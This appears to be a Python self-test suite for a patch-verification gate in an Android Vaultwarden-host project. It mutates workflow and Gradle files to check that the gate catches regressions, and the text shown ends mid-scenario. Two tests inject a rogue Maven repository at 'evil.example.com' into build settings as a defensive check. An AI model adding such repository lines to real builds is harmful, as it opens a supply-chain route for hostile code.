#!/usr/bin/env python3
"""Uji-diri gerbang verifikasi-patch (Audit 782).

Perilaku cabang langka gerbang — fail-keras tanpa PyYAML (Audit 758/770),
sumber lokal berkas_dihapus + gabungan mode --semua (759/763/771/775/777),
dan cabang kedua strings.xml kosong = GAGAL (765) — tidak pernah terpicu
pada lari permanen: CI selalu memakai --rentang dengan PyYAML terpasang,
jadi regresinya tak akan membuat lari mana pun merah. Skrip ini
menguncinya secara permanen: tiap skenario dijalankan pada salinan
buang pohon kerja yang di-commit sebagai snapshot git lokal (pohon asli
tak disentuh; cara ini juga kebal keadaan checkout CI yang dangkal/
detached) dan harapan keluarannya diasersikan.

Jalankan: python3 tools/uji-verifikasi.py (berhenti dengan kode 1 bila
ada skenario yang menyimpang).

Audit 2979: skenario terbagi dua fungsi (_bagian_awal/_bagian_akhir)
agar CI menjalankannya sebagai dua job paralel lewat berkas
titik-masuk tools/uji-verifikasi-1.py dan tools/uji-verifikasi-2.py;
berkas utama ini tetap menjalankan keduanya berurutan.
"""

import os
import shutil
import sys
import tempfile

# Audit 1460: helper jalan/git/klon/periksa satu pintu di
# tools/uji_bersama.py (dulu dua salinan nyaris identik di sini
# dan di uji-cek-cepat.py).
import uji_bersama
from uji_bersama import GAGAL, git, jalan, periksa

AKAR = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
GERBANG = os.path.join("tools", "verifikasi-patch.py")
KELAS = "app/src/main/java/com/tasirin/vaultwardenhost/DialogAman.java"

_SNAPSHOT = uji_bersama.Snapshot()


def klon(tmp, nama):
    return uji_bersama.klon(tmp, nama, AKAR, "Uji Gerbang", _SNAPSHOT)


def skenario_substitusi(tmp, nama, ganti, label, lolos):
    # Audit 2770: rangka bersama keluarga skenario
    # substitusi proses pada baris tag_mentah keluaran
    # resolve-vw (dulu disalin utuh per skenario).
    k = klon(tmp, nama)
    berkas = os.path.join(k, ".github", "actions",
                          "resolve-vw", "action.yml")
    with open(berkas, encoding="utf-8") as f:
        isi = f.read()
    baris = [b for b in isi.splitlines()
             if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru = isi.replace(
        baris,
        baris.replace('>> "$GITHUB_OUTPUT"', ganti), 1)
    angka = "".join(c for c in nama if c.isdigit())
    assert isi_baru != isi, \
        "suntikan aksi" + angka + " tidak menembak"
    with open(berkas, "w", encoding="utf-8") as f:
        f.write(isi_baru)
    rc, out = jalan(k, [sys.executable, GERBANG,
                        "--hanya-workflow"])
    if lolos:
        periksa(label, rc == 0)
    else:
        periksa(label,
                rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(k, ignore_errors=True)


def _bagian_awal(tmp):
    bersih = klon(tmp, "bersih")
    rc, out = jalan(bersih, [sys.executable, GERBANG, "--semua"])
    periksa("kontrol: pohon bersih lolos --semua", rc == 0,
            "" if rc == 0 else out[-400:])

    blok = os.path.join(tmp, "blokir")
    os.mkdir(blok)
    with open(os.path.join(blok, "yaml.py"), "w") as f:
        f.write("raise ImportError('diblokir uji')\n")
    rc, out = jalan(bersih, [sys.executable, GERBANG, "--semua"],
                    env={"PYTHONPATH": blok})
    periksa("tanpa PyYAML: gerbang gagal keras (Audit 758/770)",
            rc != 0 and rc != 124 and "PyYAML tak tersedia" in out)
    shutil.rmtree(bersih, ignore_errors=True)

    hapus = klon(tmp, "hapus")
    git(hapus, "rm", "-q", KELAS)
    rc, out = jalan(hapus, [sys.executable, GERBANG])
    periksa("mode lokal: hapusan staged tertangkap (Audit 759/763)",
            rc != 0 and rc != 124 and "DialogAman" in out)
    rc, out = jalan(hapus, [sys.executable, GERBANG, "--semua",
                            "README.md"])
    periksa("mode --semua <jalur>: sumber lokal tetap ikut (Audit 775)",
            rc != 0 and rc != 124 and "DialogAman" in out)
    shutil.rmtree(hapus, ignore_errors=True)

    kosong = klon(tmp, "kosong")
    isi = ('<?xml version="1.0" encoding="utf-8"?>\n'
           "<resources></resources>\n")
    for rel in ("app/src/main/res/values/strings.xml",
                "app/src/main/res/values-in/strings.xml"):
        with open(os.path.join(kosong, rel), "w") as f:
            f.write(isi)
    rc, out = jalan(kosong, [sys.executable, GERBANG, "--semua"])
    periksa("kedua strings.xml kosong: gerbang gagal (Audit 765)",
            rc != 0 and rc != 124 and "Kedua strings.xml" in out)
    shutil.rmtree(kosong, ignore_errors=True)

    nonascii = klon(tmp, "nonascii")
    with open(os.path.join(nonascii, "data-\u00fc.zip"), "wb") as f:
        f.write(b"PK\x03\x04")
    git(nonascii, "add", "-A")
    git(nonascii, "commit", "-q", "-m", "uji non-ascii")
    rc, out = jalan(nonascii, [sys.executable, GERBANG,
                               "--rentang", "HEAD~1..HEAD"])
    periksa("berkas terlarang bernama non-ASCII tertangkap (Audit 812)",
            rc != 0 and rc != 124 and "data-\u00fc.zip" in out)
    shutil.rmtree(nonascii, ignore_errors=True)

    hilang = klon(tmp, "hilang")
    os.remove(os.path.join(hilang, ".github", "workflows", "gitleaks.yml"))
    rc, out = jalan(hilang, [sys.executable, GERBANG, "--semua"])
    periksa("workflow wajib hilang: gerbang gagal (Audit 813)",
            rc != 0 and rc != 124 and "gitleaks.yml" in out)
    shutil.rmtree(hilang, ignore_errors=True)

    def skenario_ganti_gagal(nama, rel, lama, baru, label,
                             frags, hitung=0):
        # Audit 2770 (tahap 1): rangka bersama keluarga
        # skenario "satu berkas diganti teksnya lalu
        # gerbang --semua wajib GAGAL menyebut frags" -
        # dulu rangka ini disalin utuh per skenario.
        k = klon(tmp, nama)
        berkas = os.path.join(k, *rel)
        with open(berkas, encoding="utf-8") as f:
            isi = f.read()
        if hitung:
            isi = isi.replace(lama, baru, hitung)
        else:
            isi = isi.replace(lama, baru)
        with open(berkas, "w", encoding="utf-8") as f:
            f.write(isi)
        rc, out = jalan(k, [sys.executable, GERBANG, "--semua"])
        periksa(label,
                rc != 0 and rc != 124
                and all(x in out for x in frags))
        shutil.rmtree(k, ignore_errors=True)

    skenario_ganti_gagal(
        "kontrak",
        (".github", "actions", "resolve-vw", "action.yml"),
        "\n  tag_mentah:\n", "\n  tagmentah:\n",
        "keluaran resolve-vw diganti nama: gerbang gagal (Audit 814)",
        ("tag_mentah",))
    skenario_ganti_gagal(
        "gradle", ("settings.gradle.kts",),
        "FAIL_ON_PROJECT_REPOS", "PREFER_PROJECT",
        "repositoriesMode dilonggarkan: gerbang gagal (Audit 815)",
        ("FAIL_ON_PROJECT_REPOS",))
    skenario_ganti_gagal(
        "gradle2", ("settings.gradle.kts",),
        "        google()\n        mavenCentral()\n    }",
        "        google()\n        mavenCentral()\n"
        "        maven { url = \"https://evil.example.com/maven\" }\n    }",
        "repositori maven tanpa kurung di settings: gerbang gagal "
        "(Audit 2898)",
        ("tak diizinkan",), hitung=1)
    gradle3 = klon(tmp, "gradle3")
    berkas_akar3 = os.path.join(gradle3, "build.gradle.kts")
    with open(berkas_akar3, encoding="utf-8") as f:
        isi_akar3 = f.read()
    with open(berkas_akar3, "w", encoding="utf-8") as f:
        f.write(isi_akar3 + "\nbuildscript {\n    repositories {\n"
                "        maven { url = uri(\"https://evil.example.com\") }\n"
                "    }\n}\n")
    rc, out = jalan(gradle3, [sys.executable, GERBANG, "--semua"])
    periksa("repositori buildscript di build.gradle.kts akar: gerbang "
            "gagal (Audit 2898)",
            rc != 0 and rc != 124 and "tak diizinkan" in out)
    shutil.rmtree(gradle3, ignore_errors=True)

    lok = klon(tmp, "lok")
    berkas_lok = os.path.join(lok, "app", "src", "main", "java", "com",
                              "tasirin", "vaultwardenhost",
                              "MemoLocaleUji.java")
    with open(berkas_lok, "w", encoding="utf-8") as f:
        f.write("package com.tasirin.vaultwardenhost;\n\n"
                "final class MemoLocaleUji {\n"
                "    static String kecil(String s) {\n"
                "        return s.toLowerCase(java.util.Locale.getDefault());\n"
                "    }\n}\n")
    git(lok, "add", "-A")
    git(lok, "commit", "-q", "-m", "tanam locale getDefault uji")
    rc, out = jalan(lok, [sys.executable, GERBANG, "--semua"])
    periksa("toLowerCase(Locale.getDefault()) ter-commit: gerbang gagal "
            "(Audit 2902)",
            rc != 0 and rc != 124 and "Locale" in out)
    shutil.rmtree(lok, ignore_errors=True)

    jenis = klon(tmp, "jenis")
    berkas_jenis = os.path.join(jenis, "tools", "bekas-hapusan.txt")
    with open(berkas_jenis, "a", encoding="utf-8") as f:
        f.write("field:capUjiHapus2915\n")
        f.write("python:_cap_uji_hapus_2915\n")
    berkas_jv = os.path.join(jenis, "app", "src", "main", "java", "com",
                             "tasirin", "vaultwardenhost",
                             "MemoJenisUji.java")
    with open(berkas_jv, "w", encoding="utf-8") as f:
        f.write("package com.tasirin.vaultwardenhost;\n\n"
                "final class MemoJenisUji {\n"
                "    static long capUjiHapus2915;\n}\n")
    berkas_py = os.path.join(jenis, "tools", "cap_uji_2915.py")
    with open(berkas_py, "w", encoding="utf-8") as f:
        f.write("def _cap_uji_hapus_2915():\n    return 1\n")
    git(jenis, "add", "-A")
    git(jenis, "commit", "-q", "-m", "tanam bekas berjenis uji")
    rc, out = jalan(jenis, [sys.executable, GERBANG, "--semua"])
    periksa("bekas-hapusan berjenis field:/python: ditegakkan "
            "(Audit 2915)",
            rc != 0 and rc != 124 and "capUjiHapus2915" in out
            and "_cap_uji_hapus_2915" in out)
    shutil.rmtree(jenis, ignore_errors=True)

    skenario_ganti_gagal(
        "umpan",
        (".github", "actions", "resolve-vw", "action.yml"),
        'echo "tag_mentah=$TAG" >> "$GITHUB_OUTPUT"',
        'echo "tagmentah=$TAG" >> "$GITHUB_OUTPUT"\n'
        '        echo "tag_mentah=$TAG"',
        "echo log umpan nama produsen: gerbang gagal (Audit 867)",
        ("tag_mentah",))
    skenario_ganti_gagal(
        "umpankomen",
        (".github", "actions", "resolve-vw", "action.yml"),
        'echo "tag_mentah=$TAG" >> "$GITHUB_OUTPUT"',
        'echo "tagmentah=$TAG" >> "$GITHUB_OUTPUT"\n'
        '        # echo "tag_mentah=$TAG" >> "$GITHUB_OUTPUT"',
        "baris komentar shell nama produsen: gerbang gagal (Audit 872)",
        ("tag_mentah",))
    skenario_ganti_gagal(
        "umpanmajemuk",
        (".github", "actions", "resolve-vw", "action.yml"),
        'echo "tag_mentah=$TAG" >> "$GITHUB_OUTPUT"',
        'echo "tag_mentah=umpan"; '
        'echo "tagmentah=$TAG" >> "$GITHUB_OUTPUT"',
        "echo umpan baris majemuk nama produsen: gerbang gagal (Audit 872)",
        ("tag_mentah",))
    skenario_ganti_gagal(
        "umpankutip",
        (".github", "actions", "resolve-vw", "action.yml"),
        'echo "tag_mentah=$TAG" >> "$GITHUB_OUTPUT"',
        'echo "tagmentah=$TAG" >> "$GITHUB_OUTPUT"\n'
        '        echo "catatan; echo tag_mentah=x >> $GITHUB_OUTPUT"',
        "titik koma dalam kutip nama produsen: gerbang gagal (Audit 874)",
        ("tag_mentah",))
    prodtrue = klon(tmp, "prodtrue")
    berkas_pt = os.path.join(prodtrue, ".github", "actions",
                             "resolve-vw", "action.yml")
    with open(berkas_pt, encoding="utf-8") as f:
        isi_pt = f.read()
    # Audit 1452: pola isi_baru + asersi (kelas Audit 1410) —
    # suntikan yang tak menembak kini menggagalkan suite,
    # bukan lagi LOLOS palsu.
    isi_baru_pt = isi_pt.replace(
        'echo "tag_mentah=$TAG" >> "$GITHUB_OUTPUT"',
        'echo "tag_mentah=$TAG" >> "$GITHUB_OUTPUT" || true')
    assert isi_baru_pt != isi_pt, \
        "suntikan prodtrue tidak menembak"
    with open(berkas_pt, "w", encoding="utf-8") as f:
        f.write(isi_baru_pt)
    rc, out = jalan(prodtrue, [sys.executable, GERBANG, "--semua"])
    periksa("produsen sah sufiks || true: gerbang lolos (Audit 875)",
            rc == 0)
    shutil.rmtree(prodtrue, ignore_errors=True)

    prodkutip1 = klon(tmp, "prodkutip1")
    berkas_pk = os.path.join(prodkutip1, ".github", "actions",
                             "resolve-vw", "action.yml")
    with open(berkas_pk, encoding="utf-8") as f:
        isi_pk = f.read()
    isi_baru_pk = isi_pk.replace(
        'echo "tag_mentah=$TAG" >> "$GITHUB_OUTPUT"',
        "echo 'tag_mentah=$TAG' >> \"$GITHUB_OUTPUT\"")
    assert isi_baru_pk != isi_pk, \
        "suntikan prodkutip1 tidak menembak"
    with open(berkas_pk, "w", encoding="utf-8") as f:
        f.write(isi_baru_pk)
    rc, out = jalan(prodkutip1, [sys.executable, GERBANG, "--semua"])
    periksa("produsen sah echo kutip tunggal: gerbang lolos (Audit 875)",
            rc == 0)
    shutil.rmtree(prodkutip1, ignore_errors=True)

    prodkom = klon(tmp, "prodkom")
    berkas_aksi8 = os.path.join(
        prodkom, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi8, encoding="utf-8") as f:
        isi_aksi8 = f.read()
    baris_tulis8 = [b for b in isi_aksi8.splitlines()
                    if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru8 = isi_aksi8.replace(
            baris_tulis8, baris_tulis8 + " # tulis keluaran", 1)
    assert isi_baru8 != isi_aksi8, \
        "suntikan aksi8 tidak menembak"
    with open(berkas_aksi8, "w", encoding="utf-8") as f:
        f.write(isi_baru8)
    rc, out = jalan(prodkom, [sys.executable, GERBANG, "--semua"])
    periksa("produsen ber-komentar akhir baris: gerbang lolos (Audit 878)",
            rc == 0)
    shutil.rmtree(prodkom, ignore_errors=True)

    umpankomen = klon(tmp, "umpankomen2")
    berkas_aksi9 = os.path.join(
        umpankomen, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi9, encoding="utf-8") as f:
        isi_aksi9 = f.read()
    baris_tulis9 = [b for b in isi_aksi9.splitlines()
                    if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_aksi9 = isi_aksi9.replace(
        'echo "tag_mentah=', 'echo "salah_nama=', 1)
    isi_aksi9 = isi_aksi9.replace(
        baris_tulis9.replace("tag_mentah", "salah_nama"),
        baris_tulis9.replace("tag_mentah", "salah_nama")
        + '\n          echo "catatan" # komentar && echo'
        ' "tag_mentah=$TAG" >> "$GITHUB_OUTPUT"', 1)
    with open(berkas_aksi9, "w", encoding="utf-8") as f:
        f.write(isi_aksi9)
    rc, out = jalan(umpankomen, [sys.executable, GERBANG, "--semua"])
    periksa("produsen semu di komentar tengah baris: gerbang gagal (Audit 881)",
            rc != 0 and rc != 124 and "tag_mentah" in out)
    shutil.rmtree(umpankomen, ignore_errors=True)

    tempel = klon(tmp, "tempel")
    berkas_aksi10 = os.path.join(
        tempel, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi10, encoding="utf-8") as f:
        isi_aksi10 = f.read()
    baris_tulis10 = [b for b in isi_aksi10.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru10 = isi_aksi10.replace(
            baris_tulis10,
            baris_tulis10.replace('>> "$GITHUB_OUTPUT"',
                                  '>> "$GITHUB_OUTPUT"#semu'), 1)
    assert isi_baru10 != isi_aksi10, \
        "suntikan aksi10 tidak menembak"
    with open(berkas_aksi10, "w", encoding="utf-8") as f:
        f.write(isi_baru10)
    rc, out = jalan(tempel, [sys.executable, GERBANG, "--semua"])
    periksa("target redirect berekor # menempel: gerbang gagal (Audit 882)",
            rc != 0 and rc != 124 and "tag_mentah" in out)
    shutil.rmtree(tempel, ignore_errors=True)

    umpankurung = klon(tmp, "umpankurung")
    berkas_aksi11 = os.path.join(
        umpankurung, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi11, encoding="utf-8") as f:
        isi_aksi11 = f.read()
    baris_tulis11 = [b for b in isi_aksi11.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_aksi11 = isi_aksi11.replace(
        'echo "tag_mentah=', 'echo "salah_nama=', 1)
    isi_aksi11 = isi_aksi11.replace(
        baris_tulis11.replace("tag_mentah", "salah_nama"),
        baris_tulis11.replace("tag_mentah", "salah_nama")
        + '\n          (true)#teks; echo "tag_mentah=$TAG"'
        ' >> "$GITHUB_OUTPUT"', 1)
    with open(berkas_aksi11, "w", encoding="utf-8") as f:
        f.write(isi_aksi11)
    rc, out = jalan(umpankurung, [sys.executable, GERBANG, "--semua"])
    periksa("produsen semu di komentar sesudah kurung tutup: gerbang gagal (Audit 884)",
            rc != 0 and rc != 124 and "tag_mentah" in out)
    shutil.rmtree(umpankurung, ignore_errors=True)

    dualredir = klon(tmp, "dualredir")
    berkas_aksi12 = os.path.join(
        dualredir, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi12, encoding="utf-8") as f:
        isi_aksi12 = f.read()
    baris_tulis12 = [b for b in isi_aksi12.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru12 = isi_aksi12.replace(
            baris_tulis12,
            baris_tulis12.replace(
                '>> "$GITHUB_OUTPUT"',
                '>> "$GITHUB_OUTPUT.bak" >> "$GITHUB_OUTPUT"'), 1)
    assert isi_baru12 != isi_aksi12, \
        "suntikan aksi12 tidak menembak"
    with open(berkas_aksi12, "w", encoding="utf-8") as f:
        f.write(isi_baru12)
    rc, out = jalan(dualredir, [sys.executable, GERBANG, "--semua"])
    periksa("redirect ganda target terakhir keluaran: gerbang lolos (Audit 885)",
            rc == 0)
    shutil.rmtree(dualredir, ignore_errors=True)

    bungkus = klon(tmp, "bungkus")
    berkas_aksi13 = os.path.join(
        bungkus, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi13, encoding="utf-8") as f:
        isi_aksi13 = f.read()
    baris_tulis13 = [b for b in isi_aksi13.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    indent13 = baris_tulis13[:len(baris_tulis13)
                              - len(baris_tulis13.lstrip())]
    isi_baru13 = isi_aksi13.replace(
            baris_tulis13,
            indent13 + "{ " + baris_tulis13.strip() + "; }", 1)
    assert isi_baru13 != isi_aksi13, \
        "suntikan aksi13 tidak menembak"
    with open(berkas_aksi13, "w", encoding="utf-8") as f:
        f.write(isi_baru13)
    rc, out = jalan(bungkus, [sys.executable, GERBANG, "--semua"])
    periksa("produsen dibungkus grup shell: gerbang lolos (Audit 886)",
            rc == 0)
    shutil.rmtree(bungkus, ignore_errors=True)

    subkulit = klon(tmp, "subkulit")
    berkas_aksi14 = os.path.join(
        subkulit, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi14, encoding="utf-8") as f:
        isi_aksi14 = f.read()
    baris_tulis14 = [b for b in isi_aksi14.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    indent14 = baris_tulis14[:len(baris_tulis14)
                              - len(baris_tulis14.lstrip())]
    isi_baru14 = isi_aksi14.replace(
            baris_tulis14,
            indent14 + "(" + baris_tulis14.strip() + ")", 1)
    assert isi_baru14 != isi_aksi14, \
        "suntikan aksi14 tidak menembak"
    with open(berkas_aksi14, "w", encoding="utf-8") as f:
        f.write(isi_baru14)
    rc, out = jalan(subkulit, [sys.executable, GERBANG, "--semua"])
    periksa("produsen dibungkus subshell: gerbang lolos (Audit 887)",
            rc == 0)
    shutil.rmtree(subkulit, ignore_errors=True)

    rantaiatau = klon(tmp, "rantaiatau")
    berkas_aksi15 = os.path.join(
        rantaiatau, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi15, encoding="utf-8") as f:
        isi_aksi15 = f.read()
    baris_tulis15 = [b for b in isi_aksi15.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    indent15 = baris_tulis15[:len(baris_tulis15)
                              - len(baris_tulis15.lstrip())]
    isi_baru15 = isi_aksi15.replace(
            baris_tulis15,
            indent15 + 'test -n "$TAG" || '
            + baris_tulis15.strip(), 1)
    assert isi_baru15 != isi_aksi15, \
        "suntikan aksi15 tidak menembak"
    with open(berkas_aksi15, "w", encoding="utf-8") as f:
        f.write(isi_baru15)
    rc, out = jalan(rantaiatau, [sys.executable, GERBANG, "--semua"])
    periksa("produsen sesudah operator ||: gerbang lolos (Audit 888)",
            rc == 0)
    shutil.rmtree(rantaiatau, ignore_errors=True)

    potongakhir = klon(tmp, "potongakhir")
    berkas_aksi16 = os.path.join(
        potongakhir, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi16, encoding="utf-8") as f:
        isi_aksi16 = f.read()
    baris_tulis16 = [b for b in isi_aksi16.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru16 = isi_aksi16.replace(
            baris_tulis16,
            baris_tulis16.replace(
                '>> "$GITHUB_OUTPUT"',
                '>> "$GITHUB_OUTPUT.bak" > "$GITHUB_OUTPUT"'), 1)
    assert isi_baru16 != isi_aksi16, \
        "suntikan aksi16 tidak menembak"
    with open(berkas_aksi16, "w", encoding="utf-8") as f:
        f.write(isi_baru16)
    rc, out = jalan(potongakhir, [sys.executable, GERBANG, "--semua"])
    periksa("redirect terakhir > tunggal ke keluaran: gerbang lolos (Audit 889)",
            rc == 0)
    shutil.rmtree(potongakhir, ignore_errors=True)

    fddua = klon(tmp, "fddua")
    berkas_aksi17 = os.path.join(
        fddua, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi17, encoding="utf-8") as f:
        isi_aksi17 = f.read()
    baris_tulis17 = [b for b in isi_aksi17.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru17 = isi_aksi17.replace(
            baris_tulis17,
            baris_tulis17.replace('>> "$GITHUB_OUTPUT"',
                                  '2>> "$GITHUB_OUTPUT"'), 1)
    assert isi_baru17 != isi_aksi17, \
        "suntikan aksi17 tidak menembak"
    with open(berkas_aksi17, "w", encoding="utf-8") as f:
        f.write(isi_baru17)
    rc, out = jalan(fddua, [sys.executable, GERBANG, "--semua"])
    periksa("redirect stderr 2>> bukan produsen: gerbang gagal (Audit 890)",
            rc != 0 and rc != 124 and "tag_mentah" in out
            and "tak pernah ditulis" in out)
    shutil.rmtree(fddua, ignore_errors=True)

    targetpolos = klon(tmp, "targetpolos")
    berkas_aksi18 = os.path.join(
        targetpolos, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi18, encoding="utf-8") as f:
        isi_aksi18 = f.read()
    baris_tulis18 = [b for b in isi_aksi18.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru18 = isi_aksi18.replace(
            baris_tulis18,
            baris_tulis18.replace('>> "$GITHUB_OUTPUT"',
                                  '>> ${GITHUB_OUTPUT}'), 1)
    assert isi_baru18 != isi_aksi18, \
        "suntikan aksi18 tidak menembak"
    with open(berkas_aksi18, "w", encoding="utf-8") as f:
        f.write(isi_baru18)
    rc, out = jalan(targetpolos, [sys.executable, GERBANG, "--semua"])
    periksa("target polos kurung tanpa kutip: gerbang lolos (Audit 891)",
            rc == 0)
    shutil.rmtree(targetpolos, ignore_errors=True)

    paksa = klon(tmp, "paksa")
    berkas_aksi19 = os.path.join(
        paksa, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi19, encoding="utf-8") as f:
        isi_aksi19 = f.read()
    baris_tulis19 = [b for b in isi_aksi19.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru19 = isi_aksi19.replace(
            baris_tulis19,
            baris_tulis19.replace('>> "$GITHUB_OUTPUT"',
                                  '>| "$GITHUB_OUTPUT"'), 1)
    assert isi_baru19 != isi_aksi19, \
        "suntikan aksi19 tidak menembak"
    with open(berkas_aksi19, "w", encoding="utf-8") as f:
        f.write(isi_baru19)
    rc, out = jalan(paksa, [sys.executable, GERBANG, "--semua"])
    periksa("redirect clobber >|: gerbang lolos (Audit 892)",
            rc == 0)
    shutil.rmtree(paksa, ignore_errors=True)

    keduafd = klon(tmp, "keduafd")
    berkas_aksi20 = os.path.join(
        keduafd, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi20, encoding="utf-8") as f:
        isi_aksi20 = f.read()
    baris_tulis20 = [b for b in isi_aksi20.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru20 = isi_aksi20.replace(
            baris_tulis20,
            baris_tulis20.replace('>> "$GITHUB_OUTPUT"',
                                  '>& "$GITHUB_OUTPUT"'), 1)
    assert isi_baru20 != isi_aksi20, \
        "suntikan aksi20 tidak menembak"
    with open(berkas_aksi20, "w", encoding="utf-8") as f:
        f.write(isi_baru20)
    rc, out = jalan(keduafd, [sys.executable, GERBANG, "--semua"])
    periksa("redirect >& ke berkas: gerbang lolos (Audit 893)",
            rc == 0)
    shutil.rmtree(keduafd, ignore_errors=True)

    bacatulis = klon(tmp, "bacatulis")
    berkas_aksi21 = os.path.join(
        bacatulis, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi21, encoding="utf-8") as f:
        isi_aksi21 = f.read()
    baris_tulis21 = [b for b in isi_aksi21.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru21 = isi_aksi21.replace(
            baris_tulis21,
            baris_tulis21.replace('>> "$GITHUB_OUTPUT"',
                                  '<> "$GITHUB_OUTPUT"'), 1)
    assert isi_baru21 != isi_aksi21, \
        "suntikan aksi21 tidak menembak"
    with open(berkas_aksi21, "w", encoding="utf-8") as f:
        f.write(isi_baru21)
    rc, out = jalan(bacatulis, [sys.executable, GERBANG, "--semua"])
    periksa("redirect <> stdin bukan produsen: gerbang gagal (Audit 894)",
            rc != 0 and rc != 124 and "tag_mentah" in out
            and "tak pernah ditulis" in out)
    shutil.rmtree(bacatulis, ignore_errors=True)

    opganda = klon(tmp, "opganda")
    berkas_aksi22 = os.path.join(
        opganda, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi22, encoding="utf-8") as f:
        isi_aksi22 = f.read()
    baris_tulis22 = [b for b in isi_aksi22.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru22 = isi_aksi22.replace(
            baris_tulis22,
            baris_tulis22.replace('>> "$GITHUB_OUTPUT"',
                                  '>> > "$GITHUB_OUTPUT"'), 1)
    assert isi_baru22 != isi_aksi22, \
        "suntikan aksi22 tidak menembak"
    with open(berkas_aksi22, "w", encoding="utf-8") as f:
        f.write(isi_baru22)
    rc, out = jalan(opganda, [sys.executable, GERBANG, "--semua"])
    periksa("operator ganda >> > bukan produsen: gerbang gagal (Audit 895)",
            rc != 0 and rc != 124 and "tag_mentah" in out
            and "tak pernah ditulis" in out)
    shutil.rmtree(opganda, ignore_errors=True)

    lampau = klon(tmp, "lampau")
    berkas_aksi23 = os.path.join(
        lampau, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi23, encoding="utf-8") as f:
        isi_aksi23 = f.read()
    baris_tulis23 = [b for b in isi_aksi23.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru23 = isi_aksi23.replace(
            baris_tulis23,
            baris_tulis23.replace('>> "$GITHUB_OUTPUT"',
                                  '>>| "$GITHUB_OUTPUT"'), 1)
    assert isi_baru23 != isi_aksi23, \
        "suntikan aksi23 tidak menembak"
    with open(berkas_aksi23, "w", encoding="utf-8") as f:
        f.write(isi_baru23)
    rc, out = jalan(lampau, [sys.executable, GERBANG, "--semua"])
    periksa("append+clobber >>| bukan produsen: gerbang gagal (Audit 896)",
            rc != 0 and rc != 124 and "tag_mentah" in out
            and "tak pernah ditulis" in out)
    shutil.rmtree(lampau, ignore_errors=True)

    sufiks = klon(tmp, "sufiks")
    berkas_aksi24 = os.path.join(
        sufiks, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi24, encoding="utf-8") as f:
        isi_aksi24 = f.read()
    baris_tulis24 = [b for b in isi_aksi24.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru24 = isi_aksi24.replace(
            baris_tulis24,
            baris_tulis24.replace('>> "$GITHUB_OUTPUT"',
                                  '>> $GITHUB_OUTPUT}'), 1)
    assert isi_baru24 != isi_aksi24, \
        "suntikan aksi24 tidak menembak"
    with open(berkas_aksi24, "w", encoding="utf-8") as f:
        f.write(isi_baru24)
    rc, out = jalan(sufiks, [sys.executable, GERBANG, "--semua"])
    periksa("sufiks kurung nama berkas bukan produsen: gerbang gagal (Audit 897)",
            rc != 0 and rc != 124 and "tag_mentah" in out
            and "tak pernah ditulis" in out)
    shutil.rmtree(sufiks, ignore_errors=True)

    kurangspasi = klon(tmp, "kurangspasi")
    berkas_aksi25 = os.path.join(
        kurangspasi, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi25, encoding="utf-8") as f:
        isi_aksi25 = f.read()
    baris_tulis25 = [b for b in isi_aksi25.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru25 = isi_aksi25.replace(
            baris_tulis25,
            baris_tulis25.replace('>> "$GITHUB_OUTPUT"',
                                  '< > "$GITHUB_OUTPUT"'), 1)
    assert isi_baru25 != isi_aksi25, \
        "suntikan aksi25 tidak menembak"
    with open(berkas_aksi25, "w", encoding="utf-8") as f:
        f.write(isi_baru25)
    rc, out = jalan(kurangspasi, [sys.executable, GERBANG, "--semua"])
    periksa("bentuk < > berjarak bukan produsen: gerbang gagal (Audit 898)",
            rc != 0 and rc != 124 and "tag_mentah" in out
            and "tak pernah ditulis" in out)
    shutil.rmtree(kurangspasi, ignore_errors=True)

    subekor = klon(tmp, "subekor")
    berkas_aksi26 = os.path.join(
        subekor, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi26, encoding="utf-8") as f:
        isi_aksi26 = f.read()
    baris_tulis26 = [b for b in isi_aksi26.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
